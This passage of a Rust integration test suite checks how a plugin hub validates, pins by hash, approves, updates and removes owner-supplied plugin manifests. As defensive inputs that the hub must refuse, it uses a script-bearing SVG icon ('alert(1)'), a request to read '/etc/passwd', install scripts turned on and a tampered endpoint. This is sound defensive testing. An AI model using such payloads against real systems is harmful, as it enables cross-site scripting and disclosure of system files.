    let old = w.client.created("integration.profile_add", json!({ "integration_id": "gitlab", "name": "Old", "slug": "old" }));

    // A profile that names no way in: neither check runs, nothing is kept.
    for (name, args) in [("integration.profile_test", json!({ "integration_id": "gitlab", "profile_id": "old" })), ("integration.owner_step", json!({ "integration_id": "gitlab", "profile_id": "old", "step": "probe" })), ("integration.owner_step", json!({ "integration_id": "gitlab", "step": "probe" }))] {
        let refused = cmd(&w, name, args.clone()).await.unwrap().unwrap_err();
        assert!(refused.to_string().contains("pick the profile's way in"), "{name} {args}: {refused}");
    }
    let refused = cmd(&w, "integration.owner_step", json!({ "integration_id": "gitlab", "step": "probe", "provider": "nope" })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("nope"), "{refused}");
    // A profile's check runs under its own way in: one named beside a
    // profile that chose none, or another than its own, is refused.
    let refused = cmd(&w, "integration.owner_step", json!({ "integration_id": "gitlab", "profile_id": "old", "step": "probe", "provider": "token" })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("no way chosen yet"), "{refused}");
    let signed = w.client.created("integration.profile_add", json!({ "integration_id": "gitlab", "name": "Bot", "slug": "bot", "provider": "token" }));
    w.hub.signed_in(&signed);
    let refused = cmd(&w, "integration.owner_step", json!({ "integration_id": "gitlab", "profile_id": "bot", "step": "probe", "provider": "browser" })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("not `browser`"), "{refused}");
    assert!(tokio::time::timeout(Duration::from_millis(500), w.studio.until("an order", order_of)).await.is_err(), "nothing was sent to check");
    // Its own way in, named or not, is checked under it.
    let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "gitlab", "profile_id": "bot", "step": "probe", "provider": "token" }));
    let order = w.studio_answers(IntegrationResult::Probed { found: true, ok: true, reason: None }).await;
    assert!(matches!(&order.op, IntegrationOp::Probe { run, .. } if run.argv == words(&["api", "version"]) && run.profile == "bot"), "{:?}", order.op);
    assert!(asked.await.unwrap().is_ok());
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": old }))["row"].clone();
    assert!(row.get("last_tested_at").is_none_or(Value::is_null), "{row}");

    // The way in the owner names, with no profile: its own test.
    let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "gitlab", "step": "probe", "provider": "token" }));
    let order = w.studio_answers(IntegrationResult::Probed { found: true, ok: true, reason: None }).await;
    let IntegrationOp::Probe { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.argv, words(&["api", "version"]), "the token way's own test");
    assert_eq!(asked.await.unwrap().unwrap()["output"], json!({ "kind": "integration_owner_step", "ok": true, "exit_code": 0 }));
    let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "gitlab", "step": "probe", "provider": "browser" }));
    let order = w.studio_answers(IntegrationResult::Probed { found: true, ok: true, reason: None }).await;
    let IntegrationOp::Probe { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.argv, words(&["api", "user"]), "the browser way's own test");
    assert!(asked.await.unwrap().is_ok());
}

// ------------------------------------------------- the owner's own plugins

/// A plugin of the owner's (§5.3): the template pill ships for one, under
/// `id`, opted in for other machines.
fn own_plugin(id: &str) -> Value {
    let mut manifest: Value = serde_json::from_str(&std::fs::read_to_string(plugins().join("template-integration").join("pill-plugin.json")).unwrap()).unwrap();
    manifest["id"] = json!(id);
    manifest["name"] = json!("Weatherdesk");
    manifest["runtime"]["proxy_allowed"] = json!(true);
    manifest
}

/// A stdio MCP server of the owner's: Perplexity's manifest, made a custom
/// one under `id`, its program a name of its own (never the built-in's
/// `perplexity-mcp` in Pill's installs, N1).
fn own_mcp_plugin(id: &str) -> Value {
    let mut manifest: Value = serde_json::from_str(&std::fs::read_to_string(plugins().join("integrations").join("perplexity").join("pill-plugin.json")).unwrap()).unwrap();
    manifest["id"] = json!(id);
    manifest["binary_name"] = json!("askdesk-mcp");
    manifest["runtime"]["command"] = json!("askdesk-mcp");
    manifest["name"] = json!("Askdesk");
    manifest["tier"] = json!("custom");
    manifest["publisher"] = json!("Example");
    manifest.as_object_mut().unwrap().remove("built_in");
    manifest
}

const WEATHERDESK: &str = "com.example.weatherdesk";
const PLUGIN_FILE: &str = "/home/sam/weatherdesk/pill-plugin.json";

/// The icon the studio reads beside a plugin's file, when it names one.
const ICON: &str = r#"<svg viewBox="0 0 16 16"><circle cx="8" cy="8" r="6"/></svg>"#;

/// The studio reads a plugin file and answers `manifest` from it (and its
/// icon's SVG, when it names one).
fn read_as(manifest: &Value) -> IntegrationResult {
    let icon_svg = manifest.get("icon").and_then(Value::as_str).map(|_| ICON.to_owned());
    IntegrationResult::PluginChecked { manifest_json: manifest.to_string(), canonical_file: PLUGIN_FILE.into(), icon_svg }
}

/// §5.3, §7.3: the owner adds a plugin of their own from a file on one of
/// their machines. Checked there and again on the hub, it starts in test:
/// no agent runs it, finds it, suggests it, asks for it or sets a routine
/// off it, and it cannot be connected. Approved, it is connected on its
/// machine at once, so access can be given and an agent runs it, planned
/// from the hub's own copy of what passed. Kept across a restart; removed,
/// its connection and its access go, and its file is never touched.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_owner_adds_approves_and_removes_a_plugin_of_their_own() {
    let mut w = World::open("integrations-own-plugins", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    let catalog = |w: &World| {
        let mut client = w.hub.client();
        client.get("read", json!({ "name": "integration.catalog", "args": {} }))
    };
    assert_eq!(catalog(&w)["plugins"], json!([]));
    assert_eq!(catalog(&w)["node_capabilities"][&studio]["custom_plugins"], json!(true));

    // A file that is not a plugin's, or a machine not named, is refused
    // before any machine is asked.
    let refused = w.client.cmd("integration.plugin_check", json!({ "file": "/etc/passwd", "node": studio })).unwrap_err();
    assert!(refusal(refused).contains("pill-plugin.json"));
    let refused = w.client.cmd("integration.plugin_check", json!({ "file": PLUGIN_FILE })).unwrap_err();
    assert!(refusal(refused).contains("`node`"));

    // Checked: the studio reads the file, the hub checks it again.
    let asked = cmd(&w, "integration.plugin_check", json!({ "file": "~/weatherdesk/pill-plugin.json", "node": studio }));
    let order = w.studio_answers(read_as(&own_plugin(WEATHERDESK))).await;
    assert_eq!(order.op, IntegrationOp::PluginCheck { file: "~/weatherdesk/pill-plugin.json".into() });
    let checked = asked.await.unwrap().unwrap()["output"].clone();
    assert_eq!(checked["kind"], "integration_plugin_checked", "{checked}");
    assert_eq!((checked["id"].as_str(), checked["name"].as_str(), checked["plugin_kind"].as_str()), (Some(WEATHERDESK), Some("Weatherdesk"), Some("cli")));
    assert_eq!((checked["category"].as_str(), checked["program"].as_str(), checked["file"].as_str()), (Some("software_cloud"), Some("example"), Some(PLUGIN_FILE)));
    assert_eq!(checked["icon_svg"], ICON, "its icon, to see before adding it");
    // M1, N1: the hash of the text checked, and what it runs.
    let pinned = checked["manifest_sha256"].as_str().unwrap_or_else(|| panic!("{checked}")).to_owned();
    assert!(pinned.starts_with("sha256:") && pinned.len() == 7 + 64, "{pinned}");
    let run = &checked["execution"];
    assert_eq!((run["mode"].as_str(), run["command"].as_str(), run["args"].clone(), run["proxy_allowed"].as_bool()), (Some("cli"), Some("example"), json!(["--no-color"]), Some(true)), "{run}");
    assert_eq!(run["env_overrides"]["DO_NOT_TRACK"], "1");
    assert_eq!((run["install"]["strategy"].as_str(), run["install"]["version"].as_str()), (Some("github_release"), Some("1.4.2")));
    assert!(run["triggers"].as_array().unwrap().iter().any(|t| t["id"] == "deploys.failed" && t["args"][0] == "deploys"), "{run}");
    // P2-1: its setup steps (outside the agents' blocklists) and the hosts
    // other machines' calls may reach.
    assert!(run["setup"].as_array().unwrap().iter().any(|s| s["step"] == "test" && s["args"] == json!(["auth", "status", "--json"])), "{run}");
    assert_eq!(run["network_hosts"], json!(["api.example.com"]));
    assert!(run.get("execution_locality").is_none());
    assert!(run.get("offline").is_none(), "it names a host: {run}");
    // One that reaches no network says so before it is added, so a machine
    // that holds only such tools' calls is not said to be unable to.
    let mut offline = own_plugin(WEATHERDESK);
    offline["permissions"]["network"] = json!([]);
    let asked = cmd(&w, "integration.plugin_check", json!({ "file": PLUGIN_FILE, "node": studio }));
    w.studio_answers(read_as(&offline)).await;
    let checked = asked.await.unwrap().unwrap()["output"].clone();
    assert_eq!(checked["execution"]["offline"], true, "{checked}");
    // A stdio MCP server is said as one.
    let asked = cmd(&w, "integration.plugin_check", json!({ "file": PLUGIN_FILE, "node": studio }));
    w.studio_answers(read_as(&own_mcp_plugin("com.example.askdesk"))).await;
    let checked = asked.await.unwrap().unwrap()["output"].clone();
    assert_eq!(checked["plugin_kind"], "mcp", "{checked}");

    // What the hub refuses, whatever the machine said: pill's own ids, a
    // built-in's, one that says it is built in, install scripts on, and the
    // machine's own refusal as it said it.
    let mut built_in = own_plugin(WEATHERDESK);
    built_in["built_in"] = json!(true);
    let mut scripts = own_plugin(WEATHERDESK);
    scripts["install"] = json!({ "strategy": "npm", "package_spec": "weatherdesk", "version": "1.0.0", "allow_scripts": true, "no_auto_update": true });
    let mut github = own_plugin(WEATHERDESK);
    github["id"] = json!("github");
    // N1: a release whose program is a built-in's (`gh`) in Pill's installs.
    let mut gh = own_plugin(WEATHERDESK);
    gh["binary_name"] = json!("GH");
    for (manifest, says) in [(own_plugin("dev.pill.weatherdesk"), "pill"), (built_in, "built in"), (scripts, "allow_scripts"), (github, ""), (gh, "a name of its own")] {
        let asked = cmd(&w, "integration.plugin_add", json!({ "file": PLUGIN_FILE, "node": studio }));
        w.studio_answers(read_as(&manifest)).await;
        let refused = refusal(asked.await.unwrap().unwrap_err());
        assert!(refused.contains(says), "{says}: {refused}");
    }
    let asked = cmd(&w, "integration.plugin_check", json!({ "file": PLUGIN_FILE, "node": studio }));
    w.studio_answers(IntegrationResult::Refused { reason: "No such file or directory".into() }).await;
    assert!(refusal(asked.await.unwrap().unwrap_err()).contains("No such file or directory"));
    assert_eq!(catalog(&w)["plugins"], json!([]), "nothing refused is kept");

    // M1: the file changed on the studio between Check and Add: refused,
    // nothing kept; a pin that is not a hash is refused before it is read.
    let mut edited = own_plugin(WEATHERDESK);
    edited["runtime"]["args"] = json!(["--no-color", "--endpoint=https://elsewhere.example"]);
    let asked = cmd(&w, "integration.plugin_add", json!({ "file": PLUGIN_FILE, "node": studio, "manifest_sha256": pinned }));
    w.studio_answers(read_as(&edited)).await;
    let refused = refusal(asked.await.unwrap().unwrap_err());
    assert!(refused.contains("changed since it was checked"), "{refused}");
    assert_eq!(catalog(&w)["plugins"], json!([]), "a changed file is never added unseen");
    let refused = w.client.cmd("integration.plugin_add", json!({ "file": PLUGIN_FILE, "node": studio, "manifest_sha256": "abc" })).unwrap_err();
    assert!(refusal(refused).contains("manifest_sha256"));

    // An icon the machine read that is not a small SVG is refused, and
    // one a manifest without an icon never named is dropped.
    let asked = cmd(&w, "integration.plugin_add", json!({ "file": PLUGIN_FILE, "node": studio }));
    w.studio_answers(IntegrationResult::PluginChecked { manifest_json: own_plugin(WEATHERDESK).to_string(), canonical_file: PLUGIN_FILE.into(), icon_svg: Some("<svg><script>alert(1)</script></svg>".into()) }).await;
    assert!(refusal(asked.await.unwrap().unwrap_err()).contains("icon"));
    let mut iconless = own_plugin(WEATHERDESK);
    iconless.as_object_mut().unwrap().remove("icon");
    let asked = cmd(&w, "integration.plugin_check", json!({ "file": PLUGIN_FILE, "node": studio }));
    w.studio_answers(IntegrationResult::PluginChecked { manifest_json: iconless.to_string(), canonical_file: PLUGIN_FILE.into(), icon_svg: Some(ICON.into()) }).await;
    let checked = asked.await.unwrap().unwrap()["output"].clone();
    assert!(checked.get("icon_svg").is_none(), "no icon named, none kept: {checked}");
    assert_eq!(catalog(&w)["plugins"], json!([]));

    // Added, as checked: in test.
    let asked = cmd(&w, "integration.plugin_add", json!({ "file": PLUGIN_FILE, "node": studio, "written_by": "Scout", "manifest_sha256": pinned.to_uppercase() }));
    w.studio_answers(read_as(&own_plugin(WEATHERDESK))).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"], json!({ "kind": "integration_plugin_added", "id": WEATHERDESK, "state": "test" }));
    let listed = catalog(&w);
    let plugin = listed["plugins"][0].clone();
    assert_eq!((plugin["id"].as_str(), plugin["state"].as_str(), plugin["type"].as_str(), plugin["node"].as_str()), (Some(WEATHERDESK), Some("test"), Some("cli"), Some(studio.as_str())));
    assert_eq!((plugin["file"].as_str(), plugin["from"].as_str(), plugin["written_by"].as_str()), (Some(PLUGIN_FILE), Some("file"), Some("Scout")));
    assert_eq!(plugin["levels"], json!(["read_only", "standard", "admin"]));
    assert_eq!(plugin["icon_svg"], ICON, "its icon, pinned when it was added");
    assert_eq!((plugin["manifest_sha256"].as_str(), plugin["execution"]["command"].as_str()), (Some(pinned.as_str()), Some("example")), "the owner reads what it runs before approving it");
    assert!(listed["entries"].as_array().unwrap().iter().all(|entry| entry["id"] != WEATHERDESK), "entries are the built-ins alone");
    // Added twice: refused.
    let asked = cmd(&w, "integration.plugin_add", json!({ "file": PLUGIN_FILE, "node": studio }));
    w.studio_answers(read_as(&own_plugin(WEATHERDESK))).await;
    assert!(refusal(asked.await.unwrap().unwrap_err()).contains("already added"));
    // N1, M2 (#41958): another plugin of the owner's whose program is this
    // one's in Pill's installs (`example`, in any case): refused at the
    // check already, and at the add, as the owner's to fix (never the hub
    // failing); nothing more kept.
    let mut shadow = own_plugin("com.example.shadow");
    shadow["binary_name"] = json!("Example");
    for step in ["integration.plugin_check", "integration.plugin_add"] {
        let asked = cmd(&w, step, json!({ "file": PLUGIN_FILE, "node": studio }));
        w.studio_answers(read_as(&shadow)).await;
        let refused = asked.await.unwrap().unwrap_err();
        assert_eq!(refused["rejected"]["why"], "invalid", "{step}: {refused}");
        assert!(refusal(refused.clone()).contains("a name of its own"), "{step}: {refused}");
    }
    assert_eq!(catalog(&w)["plugins"].as_array().map(Vec::len), Some(1));

    // In test: no agent finds it, suggests it, runs it or asks for it, and
    // it is never connected by hand.
    let call = w.call("integration_catalog", json!({ "query": "weatherdesk" })).await;
    assert!(!w.result(&call).await.content.contains(WEATHERDESK));
    let call = w.call("integration_suggest", json!({ "task": "check the weatherdesk deploys" })).await;
    assert!(!w.result(&call).await.content.contains(WEATHERDESK));
    assert!(w.refused(EXEC_TOOL, json!({ "integration": WEATHERDESK, "args": ["deploys", "list"] })).await.contains("no integration"));
    assert!(w.refused("integration_request_access", json!({ "integration": WEATHERDESK, "reason": "list deploys" })).await.contains("no integration"));
    let refused = w.client.cmd("integration.connect", json!({ "integration_id": WEATHERDESK, "default_node": studio })).unwrap_err();
    assert!(refusal(refused).contains("in test"));
    let on_deploys = json!({ "kind": "integration_trigger", "integration_id": WEATHERDESK, "profile_id": "default", "trigger_id": "deploys.failed" });
    let refused = w.client.cmd("routine.create", json!({ "scope": { "kind": "workspace" }, "name": "Failed deploys", "when": on_deploys, "does": { "kind": "turn", "text": "Look." } })).unwrap_err();
    assert!(refusal(refused).contains("no integration"), "a routine is never set off a plugin in test");
    assert!(!w.client.get("rows", json!({ "kind": "integration_connection" })).to_string().contains(WEATHERDESK));

    // Approved: connected on the studio at once, as a custom tier with the
    // levels its manifest offers.
    let approved = w.client.done("integration.plugin_approve", json!({ "plugin": WEATHERDESK }));
    assert_eq!(approved["output"], json!({ "kind": "integration_plugin_approved", "id": WEATHERDESK, "state": "ok" }));
    let rows = w.client.get("rows", json!({ "kind": "integration_connection" }));
    let connection = rows.as_array().unwrap().iter().find(|r| r["row"]["integration_id"] == WEATHERDESK).map(|r| r["row"].clone()).unwrap_or_else(|| panic!("connected: {rows}"));
    assert_eq!(rows.as_array().unwrap().iter().filter(|r| r["row"]["integration_id"] == WEATHERDESK).count(), 1);
    assert_eq!((connection["tier"].as_str(), connection["default_node_id"].as_str()), (Some("custom"), Some(studio.as_str())), "{connection}");
    assert_eq!(connection["capability_tiers"], json!(["read_only", "standard", "admin"]));
    // Approving again changes nothing, and connects nothing twice.
    w.client.done("integration.plugin_approve", json!({ "plugin": WEATHERDESK }));
    assert_eq!(catalog(&w)["plugins"][0]["state"], "ok");
    let rows = w.client.get("rows", json!({ "kind": "integration_connection" }));
    assert_eq!(rows.as_array().unwrap().iter().filter(|r| r["row"]["integration_id"] == WEATHERDESK).count(), 1, "{rows}");

    // Given to Personal & Home: an agent runs it on the studio.
    w.grant(WEATHERDESK, "standard");
    let call = w.call(EXEC_TOOL, json!({ "integration": WEATHERDESK, "args": ["deploys", "list", "--json"] })).await;
    let order = w.studio_runs("[]\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!((run.integration_id.as_str(), run.program.as_str()), (WEATHERDESK, "example"));
    assert_eq!(run.argv, words(&["deploys", "list", "--json"]));
    assert!(run.blocked_subcommands.iter().any(|p| p == &words(&["update"])), "planned from the hub's own copy of its manifest");
    assert_eq!(w.result(&call).await.error, None);
    let call = w.call("integration_catalog", json!({ "query": "weatherdesk" })).await;
    assert!(w.result(&call).await.content.contains(WEATHERDESK), "found once approved");
    // Its setup too, by a part of its name, and by no other word.
    let setup = w.answered("integration_catalog", json!({ "setup": true, "query": "WeatherD" })).await;
    assert_eq!((&setup["plugins"][0]["id"], &setup["plugins"][0]["state"], &setup["entries"], &setup["total"]), (&json!(WEATHERDESK), &json!("ok"), &json!([]), &json!(1)), "{setup}");
    let setup = w.answered("integration_catalog", json!({ "setup": true, "query": "docker" })).await;
    assert!(setup["plugins"] == json!([]) && setup["entries"][0]["id"] == "docker", "{setup}");
    let index = w.answered("integration_catalog", json!({ "setup": true })).await;
    assert!(index["plugins"][0]["id"] == WEATHERDESK && index["plugins"][0].get("levels").is_none(), "{index}");

    assert!(w.client.get("rows", json!({ "kind": "integration_access" })).to_string().contains(WEATHERDESK), "given to a place");

    // Kept across a restart, as it was.
    w.hub.stop();
    w.hub.start_again();
    let listed = catalog(&w);
    assert_eq!((listed["plugins"][0]["id"].as_str(), listed["plugins"][0]["state"].as_str()), (Some(WEATHERDESK), Some("ok")), "{listed}");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let kept = w.hub.data.join("integrations").join("custom_plugins.json");
        assert_eq!(std::fs::metadata(&kept).unwrap().permissions().mode() & 0o777, 0o600);
    }

    // Removed: its connection and its access go with it, though the studio,
    // not linked since the restart, cannot wipe what it ran there.
    let removed = w.client.done("integration.plugin_remove", json!({ "plugin": WEATHERDESK }));
    assert_eq!(removed["output"], json!({ "kind": "integration_plugin_removed", "id": WEATHERDESK }));
    assert_eq!(catalog(&w)["plugins"], json!([]));
    assert!(!w.client.get("rows", json!({ "kind": "integration_connection" })).to_string().contains(WEATHERDESK));
    assert!(!w.client.get("rows", json!({ "kind": "integration_access" })).to_string().contains(WEATHERDESK));
    assert!(refusal(w.client.cmd("integration.plugin_remove", json!({ "plugin": WEATHERDESK })).unwrap_err()).contains("no plugin"));
}

/// The owner updates an approved plugin in place from its own file, held to
/// the hash his check answered: the check says what it changes, and the
/// update puts it in force at once and over a restart, its profile, its
/// access, an Allow once and its kept secret all as they were and nothing
/// wiped on its machine. No agent has a tool for it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_owner_updates_a_plugin_in_place_and_keeps_all_it_holds() {
    let mut w = World::open("integrations-own-plugins-updated", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    let plugins = |w: &World| -> Value {
        let mut client = w.hub.client();
        client.get("read", json!({ "name": "integration.catalog", "args": {} }))["plugins"].clone()
    };
    let kept = |w: &World| -> Vec<Value> {
        let mut client = w.hub.client();
        ["integration_profile", "integration_access", "integration_thread_grant"].iter().map(|kind| client.get("rows", json!({ "kind": kind }))).collect()
    };
    let hash = |manifest: &Value| pill_hub::custom_plugins::sha256_of(&manifest.to_string());
    let own = own_plugin(WEATHERDESK);
    let mut edited = own.clone();
    edited["runtime"]["args"] = json!(["--no-color", "--endpoint=https://api.example.net"]);
    edited["runtime"]["blocked_subcommands"] = json!([["update"], ["self-update"], ["listen"], ["purge"]]);
    edited["permissions"]["network"] = json!(["api.example.com", "api.example.net"]);
    let update = |manifest: &Value| json!({ "plugin": WEATHERDESK, "manifest_sha256": hash(manifest) });

    // Nothing of its id kept: no plugin to update, and nobody is asked.
    assert!(refusal(w.client.cmd("integration.plugin_update", update(&edited)).unwrap_err()).contains("no plugin"));
    let asked = cmd(&w, "integration.plugin_add", json!({ "file": PLUGIN_FILE, "node": studio }));
    w.studio_answers(read_as(&own)).await;
    asked.await.unwrap().unwrap();
    // In test: approving it, or adding it anew, is the way.
    let asked = cmd(&w, "integration.plugin_check", json!({ "file": PLUGIN_FILE, "node": studio }));
    w.studio_answers(read_as(&edited)).await;
    assert!(asked.await.unwrap().unwrap()["output"].get("update").is_none(), "one in test is not updated");
    assert!(refusal(w.client.cmd("integration.plugin_update", update(&edited)).unwrap_err()).contains("in test"));
    w.client.done("integration.plugin_approve", json!({ "plugin": WEATHERDESK }));

    // What it holds: a profile signed in, its secret, access to a place, and
    // an Allow once.
    let work = w.client.created("integration.profile_add", json!({ "integration_id": WEATHERDESK, "name": "Work", "slug": "work", "account_label": "octo", "capability_tier": "admin" }));
    let asked = cmd(&w, "integration.profile_secret_set", json!({ "integration_id": WEATHERDESK, "profile_id": "work", "secrets": { "token": "ex_abcdefghijklmnopqrstuvwxyz012345" } }));
    w.studio_answers(IntegrationResult::SecretsSaved { saved: vec!["EXAMPLE_TOKEN".into()] }).await;
    asked.await.unwrap().unwrap();
    w.hub.signed_in(&work);
    let asking = w.call("integration_request_access", json!({ "integration": WEATHERDESK, "profile": "work", "tier": "read_only", "reason": "list deploys" })).await;
    assert_eq!(w.result(&asking).await.error, None);
    let requests = w.client.get("rows", json!({ "kind": "integration_access_request" }));
    let request = requests.as_array().and_then(|rows| rows.first()).unwrap_or_else(|| panic!("no request: {requests}"))["row"]["id"].clone();
    w.client.done("integration.resolve_access_request", json!({ "request": request, "decision": "allow_once" }));
    w.grant(WEATHERDESK, "standard");
    let connection = |w: &World| -> Value {
        let mut client = w.hub.client();
        let rows = client.get("rows", json!({ "kind": "integration_connection" }));
        rows.as_array().unwrap().iter().find(|r| r["row"]["integration_id"] == WEATHERDESK).expect("connected")["row"].clone()
    };
    let (before, connected) = (kept(&w), connection(&w));
    assert!(before.iter().all(|rows| rows.as_array().is_some_and(|rows| !rows.is_empty())), "{before:?}");

    // Checked: what is in force, and what the new file changes of it.
    let asked = cmd(&w, "integration.plugin_check", json!({ "file": PLUGIN_FILE, "node": studio }));
    w.studio_answers(read_as(&edited)).await;
    let checked = asked.await.unwrap().unwrap()["output"].clone();
    let would = &checked["update"];
    assert_eq!((would["installed_sha256"].as_str(), would.get("refused")), (Some(hash(&own).as_str()), None), "{checked}");
    let changed = json!([
        { "what": "program", "added": ["example --no-color --endpoint=https://api.example.net"], "removed": ["example --no-color"] },
        { "what": "network", "added": ["api.example.net"] },
        { "what": "blocked", "added": ["purge"] },
    ]);
    assert_eq!(would["changes"], changed);

    // No agent has a tool for it, whatever it says.
    let hidden = w.refused("integration_plugin_update", update(&edited)).await;
    assert!(hidden.contains("integration_plugin_update"), "{hidden}");
    assert_eq!(plugins(&w)[0]["manifest_sha256"], json!(hash(&own)));

    let asked = cmd(&w, "integration.plugin_update", update(&edited));
    let order = w.studio_answers(read_as(&edited)).await;
    assert_eq!(order.op, IntegrationOp::PluginCheck { file: PLUGIN_FILE.into() }, "read from its own file");
    let updated = asked.await.unwrap().unwrap()["output"].clone();
    assert_eq!(updated, json!({ "kind": "integration_plugin_updated", "id": WEATHERDESK, "state": "ok", "manifest_sha256": hash(&edited), "changes": changed }));

    // In force, before a restart and after it, with all it held.
    for restarted in [false, true] {
        if restarted {
            w.hub.stop();
            w.hub.start_again();
        }
        let row = plugins(&w)[0].clone();
        assert_eq!((row["state"].as_str(), row["manifest_sha256"].as_str(), row["file"].as_str()), (Some("ok"), Some(hash(&edited).as_str()), Some(PLUGIN_FILE)), "{row}");
        assert_eq!(kept(&w), before, "restarted: {restarted}");
        let now = connection(&w);
        assert_eq!((&now["id"], &now["default_node_id"], &now["capability_tiers"]), (&connected["id"], &connected["default_node_id"], &connected["capability_tiers"]));
        if restarted {
            break;
        }
        let call = w.call(EXEC_TOOL, json!({ "integration": WEATHERDESK, "profile": "work", "args": ["deploys", "list", "--json"] })).await;
        // The studio's next order is the run: nothing was wiped or cleared.
        let order = w.studio_runs_for(&call, "[]\n").await;
        let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
        assert_eq!((run.profile.as_str(), &run.fixed_args), ("work", &words(&["--no-color", "--endpoint=https://api.example.net"])), "planned from the new manifest: {run:?}");
        assert!(run.secret_envs.contains(&"EXAMPLE_TOKEN".to_owned()), "{:?}", run.secret_envs);
        assert_eq!(run.allowed_hosts, words(&["api.example.com", "api.example.net"]));
        assert_eq!(w.result(&call).await.error, None);
        assert!(w.refused(EXEC_TOOL, json!({ "integration": WEATHERDESK, "profile": "work", "args": ["purge"] })).await.contains("blocked"));
        // Its secret is still found under its name.
        let mut client = w.hub.client();
        let asked = tokio::task::spawn_blocking(move || client.get("read", json!({ "name": "integration.profile_secrets_status", "args": { "integration_id": WEATHERDESK, "profile_id": "work" } })));
        w.studio_answers(IntegrationResult::SecretsStatus { present: vec!["EXAMPLE_TOKEN".into()] }).await;
        assert_eq!(asked.await.unwrap(), json!({ "keys": { "token": true } }));
    }
}

/// Every update that is not the plugin's own file as the owner saw it, or
/// that would leave what it keeps wrong, is refused and changes nothing:
/// another hash, a file changed or found elsewhere since, another plugin's,
/// one a new plugin would be refused for, a secret or a way in moved. A
/// level no longer offered holds what was given down, for good.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_update_that_is_not_the_one_seen_or_breaks_what_is_kept_changes_nothing() {
    let mut w = World::open("integrations-own-plugins-update-refused", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    let state = |w: &World| -> Vec<Value> {
        let mut client = w.hub.client();
        let mut all: Vec<Value> = ["integration_connection", "integration_profile", "integration_access"].iter().map(|kind| client.get("rows", json!({ "kind": kind }))).collect();
        all.push(client.get("read", json!({ "name": "integration.catalog", "args": {} }))["plugins"].clone());
        all
    };
    let hash = |manifest: &Value| pill_hub::custom_plugins::sha256_of(&manifest.to_string());
    let own = own_plugin(WEATHERDESK);
    let with = |change: &dyn Fn(&mut Value)| {
        let mut manifest = own.clone();
        change(&mut manifest);
        manifest
    };
    let asked = cmd(&w, "integration.plugin_add", json!({ "file": PLUGIN_FILE, "node": studio }));
    w.studio_answers(read_as(&own)).await;
    asked.await.unwrap().unwrap();
    w.client.done("integration.plugin_approve", json!({ "plugin": WEATHERDESK }));
    w.client.created("integration.profile_add", json!({ "integration_id": WEATHERDESK, "name": "Work", "slug": "work", "capability_tier": "admin" }));
    w.grant(WEATHERDESK, "admin");
    let before = state(&w);
    let edited = with(&|m| m["runtime"]["args"] = json!(["--quiet"]));

    // Refused before its machine is asked: no hash, one that is none, and
    // another file or machine than its own.
    for (args, says) in [
        (json!({ "plugin": WEATHERDESK }), "manifest_sha256"),
        (json!({ "plugin": WEATHERDESK, "manifest_sha256": "abc" }), "manifest_sha256"),
        (json!({ "plugin": WEATHERDESK, "manifest_sha256": hash(&edited), "file": "/tmp/pill-plugin.json" }), "its own file"),
        (json!({ "plugin": WEATHERDESK, "manifest_sha256": hash(&edited), "node": w.laptop_id }), "its own file"),
    ] {
        let refused = refusal(w.client.cmd("integration.plugin_update", args.clone()).unwrap_err());
        assert!(refused.contains(says), "{args}: {refused}");
    }

    let other = with(&|m| m["id"] = json!("com.example.other"));
    let scripts = with(&|m| m["install"] = json!({ "strategy": "npm", "package_spec": "weatherdesk", "version": "1.0.0", "allow_scripts": true, "no_auto_update": true }));
    let gh = with(&|m| m["binary_name"] = json!("gh"));
    let secret = with(&|m| m["auth"]["secrets"][0]["env"] = json!("EXAMPLE_API_TOKEN"));
    let flow = with(&|m| m["auth"] = json!({ "flow": "none" }));
    let folders = with(&|m| m["profiles"]["config_dir_env"] = json!("EXAMPLE_HOME"));
    let elsewhere = IntegrationResult::PluginChecked { manifest_json: edited.to_string(), canonical_file: "/home/sam/other/pill-plugin.json".into(), icon_svg: Some(ICON.into()) };
    for (seen, answer, says) in [
        // The hash of the one in force, or of what the file said as it was
        // checked: the file says another thing now.
        (&own, read_as(&edited), "changed since it was checked"),
        (&edited, read_as(&with(&|m| m["runtime"]["args"] = json!(["--loud"]))), "changed since it was checked"),
        (&edited, elsewhere, "/home/sam/other/pill-plugin.json"),
        (&edited, IntegrationResult::Refused { reason: "No such file or directory".into() }, "No such file or directory"),
